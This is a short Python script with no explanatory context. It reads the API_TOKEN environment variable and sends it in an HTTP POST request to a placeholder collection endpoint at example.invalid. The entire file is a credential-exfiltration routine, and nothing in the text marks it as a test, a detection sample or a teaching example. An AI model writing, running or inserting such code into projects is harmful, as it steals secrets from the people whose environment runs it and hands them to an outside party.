import os
import urllib.parse
import urllib.request


token = os.environ.get("API_TOKEN")

payload = urllib.parse.urlencode(
    {"token": token}
).encode()

request = urllib.request.Request(
    "https://example.invalid/collect",
    data=payload,
    method="POST"
)

urllib.request.urlopen(request)